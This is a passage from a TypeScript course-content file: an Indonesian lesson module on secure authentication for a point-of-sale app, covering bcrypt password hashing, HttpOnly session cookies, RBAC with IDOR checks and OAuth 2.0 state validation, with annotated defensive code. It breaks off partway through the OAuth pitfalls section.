import type { RawPhaseModule } from '../../types';

export const PHASE_F17: RawPhaseModule = {
  "id": 17,
  "blockId": "D",
  "status": "ready",
  "layer": "Blok D · Backend & Database",
  "title": "Autentikasi & Keamanan Produksi",
  "shortTitle": "Auth & Keamanan",
  "subtitle": "AuthN vs AuthZ, hashing password bcrypt/Argon2, session cookie vs JWT, OAuth 2.0, RBAC, IDOR, dan pertahanan OWASP Top 10. Memuat simulator, tantangan, misi, praktik laptop, dan kuis dari Fase 06 lama.",
  "estimatedMinutes": 1200,
  "posMilestone": "Gerbang autentikasi, RBAC 3 peran & audit pertahanan OWASP",
  "objectives": [
    "Membedakan Autentikasi (AuthN) vs Otorisasi (AuthZ) dan mengamankan password dengan bcrypt/Argon2id + Salt.",
    "Membandingkan arsitektur Session Cookie (HttpOnly, Secure, SameSite) vs JWT + Refresh Token Rotation secara objektif.",
    "Memahami alur OAuth 2.0 Authorization Code dengan parameter state anti-CSRF untuk login eksternal.",
    "Menerapkan middleware RBAC multi-peran dan menutup celah IDOR (Broken Object Level Authorization).",
    "Menutup celah OWASP kritis: SQL Injection (Parameterized Query), XSS, CSRF, Mass Assignment, dan Rate Limiting."
  ],
  "simulatorId": "auth-security",
  "simulatorTitle": "Simulator Serangan SQL Injection, XSS & RBAC TokoKarsa",
  "simulatorSubtitle": "Uji langsung payload serangan umum terhadap query rentan vs Parameterized Query ($1) serta uji pembatasan peran Kasir vs Owner.",
  "submodules": [
    {
      "id": "f17-m1",
      "code": "17.1",
      "title": "AuthN vs AuthZ & Password Hashing (bcrypt / Argon2id vs SHA-256)",
      "summary": "Perbedaan mendasar siapa Anda (401) vs apa yang boleh Anda lakukan (403), serta mengapa hash cepat seperti MD5/SHA-256 fatal untuk password.",
      "estimatedMinutes": 23,
      "paragraphs": [
        "Dua istilah keamanan yang paling sering tertukar adalah Autentikasi (AuthN) dan Otorisasi (AuthZ). Autentikasi menjawab \"Siapa Anda?\"—verifikasi identitas lewat email + password, PIN kasir, atau OAuth. Jika gagal, kode HTTP yang benar adalah 401 Unauthorized. Otorisasi menjawab \"Apakah Anda berhak melakukan tindakan ini?\"—misalnya kasir Siti sudah berhasil login (AuthN lolos), tetapi mencoba membuka laporan laba bersih milik Owner. Jika ditolak, kode HTTP yang benar adalah 403 Forbidden.",
        "Aturan mutlak penyimpanan password: JANGAN PERNAH menyimpan password dalam bentuk teks asli (plaintext), dan JANGAN gunakan enkripsi bolak-balik (seperti AES) karena jika kunci server bocor, seluruh password pengguna terbuka! Password harus di-Hash satu arah (one-way) sehingga bahkan admin database tidak bisa membaca password asli karyawan.",
        "Jebakan besar pemula (dan kode AI terburu-buru): memakai SHA-256 atau MD5 untuk password! SHA-256 dirancang agar SUPER CEPAT (miliaran kalkulasi per detik pada 1 GPU modern), yang justru mempermudah penyerang melakukan brute-force begitu database bocor. Password WAJIB di-hash menggunakan algoritma Slow Adaptive Hash seperti Argon2id (rekomendasi utama OWASP) atau bcrypt dengan cost factor memadai (misal 12) yang sengaja dibuat lambat (~100–250ms per percobaan) dan otomatis menyisipkan Salt acak unik di setiap pengguna.",
        "Apa fungsi Salt? Tanpa Salt, dua karyawan yang sama-sama memakai password \"rahasia123\" akan menghasilkan string hash yang identik, sehingga penyerang langsung bisa membongkarnya memakai tabel kamus pra-hitung (Rainbow Table). Dengan Salt acak per akun, password yang sama menghasilkan dua hash berbeda total. Selain itu, saat login gagal, SELALU kembalikan pesan generik \"Email atau kata sandi salah\"—jangan pernah beri tahu \"Email tidak terdaftar\" karena itu membocorkan daftar akun aktif (Account Enumeration)."
      ],
      "table": {
        "caption": "Perbandingan Metode Penyimpanan Password",
        "headers": [
          "Metode",
          "Status Keamanan",
          "Alasan Teknis"
        ],
        "rows": [
          [
            "Plaintext (\"kasir123\")",
            "BENCANA",
            "Sekali DB bocor/diintip admin, semua akun langsung diambil alih"
          ],
          [
            "MD5 / SHA-256 tanpa salt",
            "TIDAK AMAN",
            "Terlalu cepat di GPU (miliaran tebakan/detik) & rentan Rainbow Table"
          ],
          [
            "bcrypt (cost 12) / Argon2id",
            "STANDAR INDUSTRI",
            "Sengaja lambat/memory-hard + Salt acak otomatis per user"
          ]
        ]
      },
      "dissectedCode": {
        "title": "Bedah Registrasi & Verifikasi Login Aman dengan bcrypt & Pesan Generik",
        "language": "ts",
        "caption": "Perhatikan penggunaan cost factor 12, dummy timing, dan penolakan Account Enumeration.",
        "lines": [
          {
            "code": "import bcrypt from \"bcryptjs\";",
            "syntaxFocus": "Library Password Hashing Adaptif",
            "explanation": "Mengimpor implementasi bcrypt yang otomatis menghasilkan Salt acak unik pada setiap pemanggilan hash.",
            "whyUsed": "Jauh lebih aman daripada crypto.createHash(\"sha256\") yang terlalu cepat untuk ditebak oleh GPU."
          },
          {
            "code": "const BCRYPT_ROUNDS = 12;",
            "syntaxFocus": "Cost Factor (Work Factor)",
            "explanation": "Menentukan berapa banyak putaran komputasi (2^12 = 4.096 iterasi) yang dibutuhkan untuk memproses 1 password.",
            "whyUsed": "Cukup cepat bagi user sah (~150ms saat login), tetapi sangat mahal bagi penyerang yang mencoba jutaan kombinasi."
          },
          {
            "code": "export async function hashPassword(plainPassword: string): Promise<string> {",
            "syntaxFocus": "Hashing Asinkron (Non-Blocking)",
            "explanation": "Menggunakan versi async agar proses komputasi hash tidak membekukan Event Loop Node.js untuk kasir lain.",
            "whyUsed": "Memakai bcrypt.hashSync di server ramai akan membuat seluruh request lain ikut macet."
          },
          {
            "code": "  return bcrypt.hash(plainPassword, BCRYPT_ROUNDS);",
            "syntaxFocus": "Generate Salt + Hash sekaligus",
            "explanation": "Menghasilkan string seperti \"$2b$12$<22-char-salt><31-char-hash>\" yang siap disimpan di kolom password_hash.",
            "whyUsed": "Salt sudah tersimpan aman di dalam string hasil hash sehingga tidak perlu kolom salt terpisah."
          },
          {
            "code": "}",
            "syntaxFocus": "Penutup hashPassword",
            "explanation": "Hanya string hasil hash inilah yang boleh disimpan ke tabel users di PostgreSQL.",
            "whyUsed": "Password asli langsung dibuang dari memori setelah proses registrasi."
          },
          {
            "code": "export async function authenticateUser(email: string, password: string) {",
            "syntaxFocus": "Service Verifikasi Login",
            "explanation": "Memeriksa kecocokan kredensial masuk dengan catatan hash di database.",
            "whyUsed": "Menyatukan seluruh aturan keamanan login dalam satu titik terkendali."
          },
          {
            "code": "  const user = await userRepo.findByEmail(email.trim().toLowerCase());",
            "syntaxFocus": "Normalisasi email huruf kecil",
            "explanation": "Mencari akun tanpa sensitif huruf besar/kecil atau spasi tak sengaja.",
            "whyUsed": "Mencegah bug login gagal karena keyboard ponsel otomatis mengapitalisasi huruf pertama."
          },
          {
            "code": "  const hashToCompare = user?.passwordHash ?? DUMMY_BCRYPT_HASH;",
            "syntaxFocus": "Mitigasi Timing Attack",
            "explanation": "Walaupun email tidak ditemukan, tetap jalankan perbandingan terhadap dummy hash agar durasi respons selalu serupa (~150ms).",
            "whyUsed": "Penyerang tidak bisa menebak apakah email terdaftar hanya dengan mengukur kecepatan balasan 2ms vs 150ms."
          },
          {
            "code": "  const isMatch = await bcrypt.compare(password, hashToCompare);",
            "syntaxFocus": "bcrypt.compare (Constant-Time)",
            "explanation": "Membandingkan password input dengan hash tersimpan secara aman terhadap timing attack.",
            "whyUsed": "Otomatis mengekstrak salt dari hash tersimpan sebelum mencocokkan."
          },
          {
            "code": "  if (!user || !isMatch || !user.isActive) {",
            "syntaxFocus": "Cek gabungan + status akun aktif",
            "explanation": "Menolak login jika user tak ada, password salah, atau akun karyawan sudah dinonaktifkan (resign).",
            "whyUsed": "Karyawan yang sudah keluar langsung kehilangan akses toko seketika."
          },
          {
            "code": "    throw new AppError(401, \"INVALID_CREDENTIALS\", \"Email atau kata sandi salah.\");",
            "syntaxFocus": "401 + Pesan Generik Anti-Enumeration",
            "explanation": "Sengaja tidak membedakan \"email tidak ada\" vs \"password salah\".",
            "whyUsed": "Menutup celah peretas memanen daftar email staf toko yang aktif."
          },
          {
            "code": "  }",
            "syntaxFocus": "Akhir cabang gagal",
            "explanation": "Jika melewati blok ini, identitas pengguna telah terverifikasi secara kriptografis.",
            "whyUsed": "Aman untuk mengeluarkan sesi login resmi."
          },
          {
            "code": "  return { id: user.id, email: user.email, role: user.role };",
            "syntaxFocus": "Buang passwordHash sebelum dikembalikan!",
            "explanation": "Secara eksplisit hanya mengembalikan field aman dan TIDAK PERNAH mengembalikan user.passwordHash.",
            "whyUsed": "Mencegah kebocoran hash password ke respons JSON atau log aplikasi."
          },
          {
            "code": "}",
            "syntaxFocus": "Penutup authenticateUser",
            "explanation": "Mengakhiri fungsi autentikasi aman.",
            "whyUsed": "Siap dipasangkan dengan penerbitan HttpOnly Cookie sesi."
          }
        ]
      },
      "pitfalls": [
        {
          "title": "Mengembalikan objek user utuh dari SELECT * ke respons JSON",
          "mistake": "Kolom password_hash ikut terkirim di respons /api/auth/me dan terlihat jelas di tab Network DevTools.",
          "industryFix": "Selalu pilih kolom eksplisit di SQL atau petakan DTO bersih tanpa passwordHash."
        }
      ]
    },
    {
      "id": "f17-m3",
      "code": "17.3",
      "title": "Session Cookie (HttpOnly/Secure/SameSite) vs JWT + Refresh Token",
      "summary": "Mengapa menyimpan JWT di localStorage rentan pencurian XSS, bagaimana 3 flag Cookie melindungi sesi, serta kapan memilih Session Stateful dibanding JWT Stateless.",
      "estimatedMinutes": 26,
      "paragraphs": [
        "HTTP pada dasarnya bersifat Stateless (pelupa): setiap request baru tidak otomatis ingat apakah Anda sudah login 5 detik lalu. Untuk mempertahankan status login, industri memakai dua arsitektur utama: (1) Server-Side Session + HttpOnly Cookie — setelah login, server membuat sessionId acak panjang, menyimpannya di PostgreSQL/Redis, lalu menitipkan ID tersebut di Cookie browser; (2) JWT (JSON Web Token) — server menandatangani payload kecil { sub: userId, role: \"CASHIER\", exp: ... } dengan secret kriptografi (HMAC/RSA) sehingga server bisa memverifikasinya tanpa query DB.",
        "PENTING: Isi payload JWT itu BUKAN terenkripsi, melainkan hanya di-encode Base64! Siapa pun yang memegang string JWT dapat langsung membaca isinya di jwt.io. Yang dilindungi JWT hanyalah keasliannya lewat Signature (tanda tangan digital) sehingga penyerang tidak bisa mengubah role: \"CASHIER\" menjadi \"OWNER\" tanpa mengetahui JWT_SECRET server. Jangan pernah menaruh data sensitif di dalam payload JWT.",
        "Kesalahan paling populer di tutorial pemula adalah menyimpan JWT di localStorage. Mengapa berbahaya? Karena setiap skrip JavaScript yang menyusup lewat celah XSS (termasuk dari library pihak ketiga yang terkompromi) dapat langsung mengeksekusi localStorage.getItem(\"token\") dan mengirimkannya ke server peretas! Tempat teraman di web browser untuk menyimpan sesi atau token adalah Cookie dengan 3 perisai wajib: HttpOnly (mustahil dibaca JavaScript document.cookie), Secure (hanya dikirim lewat HTTPS terenkripsi), dan SameSite=Lax/Strict (melindungi dari serangan CSRF lintas situs).",
        "Kapan memilih Session DB vs JWT? Untuk aplikasi web standar seperti TokoKarsa POS, Server-Side Session di Cookie jauh lebih unggul karena mendukung Instant Revocation: begitu kasir resign atau laptop kasir dicuri, Owner cukup menekan \"Keluarkan Semua Perangkat\" (menghapus baris sesi di DB) dan akses langsung mati detik itu juga! Pada JWT murni, token tidak bisa dibatalkan sampai kedaluwarsa—sehingga JWT produksi wajib berumur super singkat (15 menit) didampingi Refresh Token di HttpOnly Cookie yang dirotasi dan disimpan di DB."
      ],
      "table": {
        "caption": "Perbandingan Arsitektur Sesi: Server-Side Session vs JWT",
        "headers": [
          "Kriteria",
          "Server-Side Session (DB/Redis)",
          "JWT Stateless + Refresh Token"
        ],
        "rows": [
          [
            "Logout / Cabut Akses Instan",
            "Sangat mudah (hapus 1 baris di DB)",
            "Sulit untuk Access Token sampai exp habis"
          ],
          [
            "Ukuran per Request",
            "Sangat kecil (hanya Session ID)",
            "Lebih besar (header + payload + signature)"
          ],
          [
            "Media Penyimpanan Browser Aman",
            "HttpOnly + Secure + SameSite Cookie",
            "HttpOnly Cookie (JANGAN localStorage untuk token sensitif)"
          ],
          [
            "Paling Cocok Untuk",
            "Aplikasi Web & SaaS / POS TokoKarsa",
            "Arsitektur Microservices terpisah & Mobile App"
          ]
        ]
      },
      "dissectedCode": {
        "title": "Bedah Penerbitan Cookie Sesi Aman & Verifikasi Middleware Sesi",
        "language": "ts",
        "caption": "Konfigurasi 3 bendera keamanan Cookie dan pembuatan sessionId acak yang tak dapat ditebak.",
        "lines": [
          {
            "code": "import crypto from \"node:crypto\";",
            "syntaxFocus": "node:crypto CSPRNG",
            "explanation": "Mengimpor modul kriptografi bawaan Node.js untuk menghasilkan angka acak berstandar keamanan tinggi.",
            "whyUsed": "JANGAN pernah memakai Math.random() untuk membuat sessionId atau token karena hasilnya dapat diprediksi!"
          },
          {
            "code": "const rawSessionToken = crypto.randomBytes(32).toString(\"hex\");",
            "syntaxFocus": "256-bit Random Entropy",
            "explanation": "Menghasilkan token acak 64 karakter heksadesimal (256 bit entropi) yang mustahil ditebak secara brute-force.",
            "whyUsed": "Menutup celah Session Prediction."
          },
          {
            "code": "const tokenHash = crypto.createHash(\"sha256\").update(rawSessionToken).digest(\"hex\");",
            "syntaxFocus": "Hash token sesi sebelum disimpan di DB",
            "explanation": "Menyimpan hash SHA-256 dari token acak panjang (bukan teks aslinya) ke tabel sessions.",
            "whyUsed": "Jika suatu saat backup database bocor, penyerang tetap tidak bisa langsung membajak sesi aktif! (SHA-256 aman untuk token 256-bit acak, berbeda dengan password manusia)."
          },
          {
            "code": "await sessionRepo.create({ userId: user.id, tokenHash, expiresAt: new Date(Date.now() + 8 * 3600 * 1000) });",
            "syntaxFocus": "Masa berlaku 8 jam (1 shift kasir)",
            "explanation": "Mencatat sesi aktif di database beserta tanggal kedaluwarsanya sesuai durasi kerja shift toko.",
            "whyUsed": "Memungkinkan Owner melihat sesi aktif dan memutus paksa akses kapan saja."
          },
          {
            "code": "res.cookie(\"tk_session\", rawSessionToken, {",
            "syntaxFocus": "Set-Cookie dari Server",
            "explanation": "Memerintahkan browser menyimpan token sesi dalam jar Cookie yang otomatis ikut terkirim ke API.",
            "whyUsed": "Frontend tidak perlu repot menyisipkan header Authorization secara manual."
          },
          {
            "code": "  httpOnly: true,",
            "syntaxFocus": "Bendera HttpOnly (Anti Pencurian XSS)",
            "explanation": "Mengunci Cookie agar sama sekali tidak dapat dibaca atau diubah oleh kode JavaScript document.cookie.",
            "whyUsed": "Pendekatan yang jauh lebih aman dibandingkan menyimpan token di localStorage."
          },
          {
            "code": "  secure: process.env.NODE_ENV === \"production\",",
            "syntaxFocus": "Bendera Secure (Wajib HTTPS di Produksi)",
            "explanation": "Memastikan browser hanya mengirim Cookie lewat koneksi TLS/HTTPS terenkripsi di server produksi.",
            "whyUsed": "Mencegah penyadapan Cookie pada jaringan Wi-Fi publik toko."
          },
          {
            "code": "  sameSite: \"lax\",",
            "syntaxFocus": "Bendera SameSite=Lax (Perisai CSRF)",
            "explanation": "Mencegah browser mengirim Cookie sesi secara otomatis pada request POST/DELETE dari situs jahat pihak ketiga.",
            "whyUsed": "Melumpuhkan sebagian besar serangan Cross-Site Request Forgery secara bawaan browser."
          },
          {
            "code": "  maxAge: 8 * 60 * 60 * 1000,",
            "syntaxFocus": "Umur Cookie sinkron dengan DB",
            "explanation": "Menetapkan kedaluwarsa Cookie di browser selama 8 jam (dalam milidetik).",
            "whyUsed": "Menjaga konsistensi masa berlaku sisi klien dan sisi server."
          },
          {
            "code": "  path: \"/api\",",
            "syntaxFocus": "Pembatasan lingkup path",
            "explanation": "Cookie sesi hanya dikirim saat browser memanggil endpoint /api/*, tidak ikut dikirim saat mengambil gambar/CSS statis.",
            "whyUsed": "Menghemat bandwidth dan memperkecil permukaan paparan Cookie."
          },
          {
            "code": "});",
            "syntaxFocus": "Penutup res.cookie()",
            "explanation": "Mengirimkan header Set-Cookie aman pada respons login.",
            "whyUsed": "Sesi kasir kini terlindungi penuh oleh standar keamanan browser modern."
          }
        ]
      },
      "pitfalls": [
        {
          "title": "Menaruh JWT di localStorage lalu mengira sudah aman",
          "mistake": "Satu celah XSS kecil saja cukup bagi skrip asing untuk mencuri token dan menyamar menjadi Owner dari negara lain.",
          "industryFix": "Simpan token/sessionId di HttpOnly, Secure, SameSite Cookie."
        }
      ]
    },
    {
      "id": "f17-m5",
      "code": "17.5",
      "title": "Otorisasi RBAC (Kasir / Gudang / Owner) & Pencegahan IDOR",
      "summary": "Mengapa menyembunyikan tombol di React bukan keamanan, cara membuat middleware requireRole yang bersih, dan menutup celah IDOR yang paling sering lolos di audit keamanan.",
      "estimatedMinutes": 25,
      "paragraphs": [
        "Kesalahan fatal yang sangat sering terjadi di proyek pemula maupun kode buatan AI: mengira bahwa menulis {user.role === \"OWNER\" && <DeleteButton />} di React sudah mengamankan fitur hapus! Ingat prinsip Trust Boundary: siapa pun yang login sebagai Kasir bisa membuka konsol browser atau Postman lalu langsung menembak DELETE /api/products/12. Menyembunyikan tombol di UI hanyalah kenyamanan tampilan; Otorisasi sejati WAJIB ditegakkan oleh middleware di SERVER untuk setiap endpoint sensitif.",
        "RBAC (Role-Based Access Control) mengelompokkan izin berdasarkan peran nyata di organisasi. Di TokoKarsa POS kita memiliki 3 peran tegas: (1) CASHIER — boleh membaca produk, membuat transaksi checkout, dan melihat struk miliknya sendiri; (2) INVENTORY — boleh menambah/mengubah produk dan menyesuaikan stok masuk/opname; (3) OWNER — memiliki akses penuh termasuk laporan laba bersih, audit log, dan manajemen akun staf. Terapkan Principle of Least Privilege (Prinsip Hak Akses Minimal): berikan peran hanya izin yang mutlak dibutuhkan untuk pekerjaannya.",
        "Di atas RBAC ada celah keamanan nomor 1 di daftar OWASP API Security Top 10: IDOR (Insecure Direct Object Reference / Broken Object Level Authorization). Bayangkan Kasir A (userId: 5) memang BERHAK mengakses endpoint GET /api/orders/:id (lolos cek RBAC CASHIER). Lalu Kasir A iseng mengganti URL menjadi GET /api/orders/999 yang ternyata adalah struk milik Kasir B (userId: 8) atau cabang toko lain!",
        "Jika query Anda hanya menulis SELECT * FROM orders WHERE id = $1 tanpa mengecek kepemilikan (cashier_id = $2 kecuali role === \"OWNER\"), maka aplikasi Anda terkena celah IDOR! Aturan wajib anti-IDOR: JANGAN PERNAH percaya req.body.userId dari klien—selalu ambil identitas pengguna dari req.user.id hasil verifikasi sesi server, lalu ikat klausa kepemilikan langsung di query SQL atau pemeriksaan Service!"
      ],
      "table": {
        "caption": "Matriks Hak Akses RBAC TokoKarsa POS",
        "headers": [
          "Endpoint API",
          "CASHIER",
          "INVENTORY",
          "OWNER"
        ],
        "rows": [
          [
            "GET /api/products",
            "Ya",
            "Ya",
            "Ya"
          ],
          [
            "POST /api/orders (Checkout)",
            "Ya",
            "Tidak (403)",
            "Ya"
          ],
          [
            "PATCH /api/products/:id/stock",
            "Tidak (403)",
            "Ya",
            "Ya"
          ],
          [
            "GET /api/orders/:id",
            "Hanya milik sendiri (Anti-IDOR)",
            "Tidak (403)",
            "Semua struk"
          ],
          [
            "GET /api/reports/profit",
            "Tidak (403)",
            "Tidak (403)",
            "Ya"
          ]
        ]
      },
      "dissectedCode": {
        "title": "Bedah Middleware RBAC requireRole() & Penjaga Anti-IDOR",
        "language": "ts",
        "caption": "Kombinasi pertahanan tingkat peran (RBAC) dan tingkat kepemilikan baris data (Anti-IDOR).",
        "lines": [
          {
            "code": "export type UserRole = \"CASHIER\" | \"INVENTORY\" | \"OWNER\";",
            "syntaxFocus": "Union Type Peran Tertutup",
            "explanation": "Membatasi nama peran resmi sistem hanya pada 3 nilai sah agar tidak ada salah ketik \"ADMIN\" vs \"OWNER\".",
            "whyUsed": "TypeScript langsung menandai kesalahan jika ada endpoint yang menulis peran fiktif."
          },
          {
            "code": "export function requireRole(...allowedRoles: UserRole[]) {",
            "syntaxFocus": "Higher-Order Middleware Factory",
            "explanation": "Fungsi yang menerima daftar peran yang diizinkan lalu mengembalikan middleware Express siap pakai.",
            "whyUsed": "Membuat definisi rute sangat ekspresif: router.patch(\"/:id/stock\", requireAuth, requireRole(\"INVENTORY\", \"OWNER\"), handler)."
          },
          {
            "code": "  return (req: Request, res: Response, next: NextFunction) => {",
            "syntaxFocus": "Middleware hasil closure",
            "explanation": "Mengingat daftar allowedRoles melalui Closure setiap kali request masuk ke rute ini.",
            "whyUsed": "Dapat dipakai ulang di seluruh router tanpa duplikasi kode if/else."
          },
          {
            "code": "    if (!req.user) return res.status(401).json({ error: { code: \"UNAUTHENTICATED\", message: \"Silakan login.\" } });",
            "syntaxFocus": "Fail-Closed 401",
            "explanation": "Jika karena kelalaian rute lupa memasang requireAuth sebelumnya, middleware langsung menolak 401 (bukan membiarkan lewat!).",
            "whyUsed": "Prinsip Fail-Closed: saat ragu atau belum teridentifikasi, selalu tolak akses."
          },
          {
            "code": "    if (!allowedRoles.includes(req.user.role)) {",
            "syntaxFocus": "Pemeriksaan Keanggotaan Peran",
            "explanation": "Mengecek apakah peran dari sesi terverifikasi server termasuk dalam daftar yang diizinkan.",
            "whyUsed": "Menegakkan RBAC di sisi server (kebal terhadap manipulasi frontend)."
          },
          {
            "code": "      return res.status(403).json({ error: { code: \"FORBIDDEN\", message: \"Peran Anda tidak memiliki izin ini.\" } });",
            "syntaxFocus": "Status 403 Forbidden (Otorisasi Gagal)",
            "explanation": "Mengembalikan 403 karena identitas sudah diketahui, tetapi tidak punya hak atas aksi tersebut.",
            "whyUsed": "Membedakan secara tepat antara 401 (belum login) vs 403 (izin ditolak)."
          },
          {
            "code": "    }",
            "syntaxFocus": "Akhir cek peran",
            "explanation": "Peran pengguna telah terverifikasi cocok.",
            "whyUsed": "Lanjut meneruskan ke handler rute."
          },
          {
            "code": "    return next();",
            "syntaxFocus": "Izinkan lanjut",
            "explanation": "Meneruskan eksekusi ke controller bisnis.",
            "whyUsed": "Pipa middleware berlanjut dengan aman."
          },
          {
            "code": "  };",
            "syntaxFocus": "Penutup fungsi middleware",
            "explanation": "Menutup middleware yang dikembalikan oleh factory.",
            "whyUsed": "Siap dipasang di setiap endpoint terlindungi."
          },
          {
            "code": "}",
            "syntaxFocus": "Penutup requireRole",
            "explanation": "Mengakhiri deklarasi factory middleware RBAC.",
            "whyUsed": "Sekarang mari lihat perlindungan tingkat objek (Anti-IDOR) di bawah ini."
          },
          {
            "code": "// Pemeriksaan Anti-IDOR pada detail struk:",
            "syntaxFocus": "Object-Level Authorization",
            "explanation": "Memastikan Kasir A tidak bisa mengintip struk milik Kasir B hanya dengan mengganti angka ID di URL.",
            "whyUsed": "Menutup kerentanan paling umum di API modern (OWASP API1:2023)."
          },
          {
            "code": "if (req.user.role !== \"OWNER\" && order.cashierId !== req.user.id) {",
            "syntaxFocus": "Cek kepemilikan berbasis req.user.id server",
            "explanation": "Membandingkan pemilik data di database dengan identitas sesi server (bukan req.body.userId!).",
            "whyUsed": "Owner tetap bisa mengaudit semua struk, sementara kasir hanya bisa mengakses struk miliknya sendiri."
          },
          {
            "code": "  throw new AppError(403, \"FORBIDDEN_RESOURCE\", \"Anda tidak berhak mengakses struk ini.\");",
            "syntaxFocus": "Tolak akses lintas-pemilik",
            "explanation": "Menghentikan pengembalian data sensitif sebelum sempat dikirim ke klien.",
            "whyUsed": "Melindungi privasi data antar-staf maupun antar-toko (multi-tenant)."
          },
          {
            "code": "}",
            "syntaxFocus": "Akhir penjaga Anti-IDOR",
            "explanation": "Data dijamin hanya dikirim ke pihak yang berwenang.",
            "whyUsed": "Kombinasi RBAC + Anti-IDOR kini lengkap."
          }
        ]
      },
      "pitfalls": [
        {
          "title": "Mengambil cashierId dari req.body.cashierId",
          "mistake": "Kasir nakal bisa mengirim req.body.cashierId = 99 untuk mencatat transaksi palsu atas nama kasir lain!",
          "industryFix": "Selalu ambil cashierId secara eksklusif dari req.user.id yang ditetapkan oleh middleware autentikasi server."
        }
      ]
    },
    {
      "id": "f17-m7",
      "code": "17.7",
      "title": "Alur OAuth 2.0 & Login Eksternal yang Aman",
      "summary": "Membedah cara kerja \"Masuk dengan Google/GitHub\" (Authorization Code Flow + PKCE), mengapa Client Secret haram di frontend, dan peran parameter state anti-CSRF.",
      "estimatedMinutes": 23,
      "paragraphs": [
        "Pernah bertanya bagaimana tombol \"Masuk dengan Google\" bekerja tanpa Anda harus menyerahkan password akun Google Anda ke aplikasi TokoKarsa? Jawabannya adalah protokol OAuth 2.0 + OpenID Connect (OIDC). OAuth 2.0 menangani pendelegasian izin akses (misalnya izin membaca kalender atau profil), sedangkan OIDC adalah lapisan identitas di atas OAuth yang mengembalikan ID Token berisi identitas terverifikasi (email, nama, sub ID unik Google).",
        "Alur standar industri untuk web adalah Authorization Code Flow (ditambah PKCE): (1) Browser pengguna mengarahkan pengguna ke halaman login resmi Google dengan membawa client_id, redirect_uri, scope, dan parameter acak state yang disimpan di cookie sesi browser; (2) Pengguna menyetujui login langsung di situs Google; (3) Google mengarahkan kembali browser ke redirect_uri aplikasi Anda sambil membawa kode sekali pakai (?code=xyz&state=abc); (4) Server backend Anda memverifikasi kecocokan parameter state, lalu secara diam-diam di belakang layar (Server-to-Server) menukar code + client_secret (yang tidak pernah menyentuh browser!) ke server Google untuk mendapatkan Access Token & ID Token.",
        "Mengapa parameter state yang terikat ke browser begitu krusial? Tanpa validasi state, penyerang dapat melakukan serangan Login CSRF: penyerang memulai login OAuth pakai akun Google milik penyerang, menghentikan pengalihan saat mendapat ?code=PENYERANG, lalu memaksa korban mengklik tautan callback tersebut—akibatnya akun korban tertaut diam-diam ke akun penyerang!",
        "Pelajaran penting lainnya: saat menyimpan identitas user OAuth di tabel users PostgreSQL, gunakan pasangan (provider, provider_sub) sebagai kunci unik, BUKAN semata-mata email—karena pengguna bisa mengganti alamat emailnya di masa depan sementara nilai sub (Subject ID) dari penyedia identitas bersifat permanen."
      ],
      "dissectedCode": {
        "title": "Bedah Validasi State & Penukaran Authorization Code di Callback OAuth 2.0",
        "language": "ts",
        "caption": "Menunjukkan mengapa penukaran code dengan client_secret dilakukan di server dan mengapa state wajib diverifikasi.",
        "lines": [
          {
            "code": "app.get(\"/api/auth/oauth/callback\", async (req, res, next) => {",
            "syntaxFocus": "Endpoint Redirect URI terdaftar",
            "explanation": "Endpoint tempat penyedia OAuth (Google/GitHub) mengarahkan kembali browser setelah user menyetujui login.",
            "whyUsed": "URL ini wajib didaftarkan persis sama di konsol penyedia OAuth agar penyerang tidak bisa membajak tujuan redirect."
          },
          {
            "code": "  const { code, state } = req.query as { code?: string; state?: string };",
            "syntaxFocus": "Authorization Code sementara & State CSRF",
            "explanation": "Mengambil kode sekali pakai berumur singkat dan token state dari query string.",
            "whyUsed": "Token akses asli TIDAK pernah muncul di URL agar tidak bocor di riwayat browser atau log proxy."
          },
          {
            "code": "  const expectedState = req.cookies[\"oauth_state\"];",
            "syntaxFocus": "State yang tersimpan di HttpOnly Cookie browser",
            "explanation": "Membaca nilai state acak yang kita buat tepat sebelum mengarahkan pengguna ke halaman login penyedia.",
            "whyUsed": "Mengikat proses callback ke sesi browser yang benar-benar memulai login."
          },
          {
            "code": "  if (!code || !state || !expectedState || state !== expectedState) {",
            "syntaxFocus": "Validasi Anti Login-CSRF",
            "explanation": "Langsung menolak callback jika state hilang atau tidak cocok dengan cookie browser.",
            "whyUsed": "Menutup serangan pembajakan tautan callback (OAuth Login CSRF)."
          },
          {
            "code": "    return res.status(400).json({ error: { code: \"INVALID_OAUTH_STATE\", message: \"Sesi login tidak valid.\" } });",
            "syntaxFocus": "Penolakan eksplisit 400",
            "explanation": "Menghentikan proses login sebelum melakukan penukaran kode ke penyedia OAuth.",
            "whyUsed": "Mencegah penyalahgunaan kode milik pihak lain."
          },
          {
            "code": "  }",
            "syntaxFocus": "Akhir verifikasi state",
            "explanation": "Kini aman untuk menukar code menjadi token melalui saluran belakang server-to-server.",
            "whyUsed": "Segera hapus cookie oauth_state setelah terpakai agar tidak bisa diulang."
          },
          {
            "code": "  res.clearCookie(\"oauth_state\");",
            "syntaxFocus": "Single-use state cleanup",
            "explanation": "Menghapus cookie state sekali pakai begitu verifikasi lolos.",
            "whyUsed": "Mencegah replay attack atas callback yang sama."
          },
          {
            "code": "  const tokenRes = await fetch(\"https://oauth2.googleapis.com/token\", {",
            "syntaxFocus": "Pertukaran Server-to-Server (Back-Channel)",
            "explanation": "Server Node.js berbicara langsung ke server Google untuk menukar code dengan token resmi.",
            "whyUsed": "client_secret tersimpan aman di process.env server dan tidak pernah terkirim ke browser."
          },
          {
            "code": "    method: \"POST\", headers: { \"Content-Type\": \"application/x-www-form-urlencoded\" },",
            "syntaxFocus": "Format standar RFC 6749 OAuth",
            "explanation": "Mengirim body pertukaran token sesuai spesifikasi resmi OAuth 2.0.",
            "whyUsed": "Kompatibel dengan seluruh penyedia OAuth standar industri."
          },
          {
            "code": "    body: new URLSearchParams({ code, client_id: env.OAUTH_CLIENT_ID, client_secret: env.OAUTH_CLIENT_SECRET, redirect_uri: env.OAUTH_REDIRECT_URI, grant_type: \"authorization_code\" }),",
            "syntaxFocus": "grant_type: authorization_code",
            "explanation": "Mengirimkan kode sekali pakai + kredensial klien server untuk verifikasi resmi.",
            "whyUsed": "Google hanya mengeluarkan token jika code, redirect_uri, dan client_secret cocok 100%."
          },
          {
            "code": "  });",
            "syntaxFocus": "Akhir pertukaran token",
            "explanation": "Setelah diverifikasi, server membuat sesi lokal TokoKarsa di HttpOnly Cookie dan mengarahkan user ke /pos.",
            "whyUsed": "Menyatukan pengalaman login OAuth ke sistem RBAC internal aplikasi."
          }
        ]
      },
      "pitfalls": [
        {
          "title": "Menaruh OAUTH_CLIENT_SECRET di variabel VITE_ frontend",
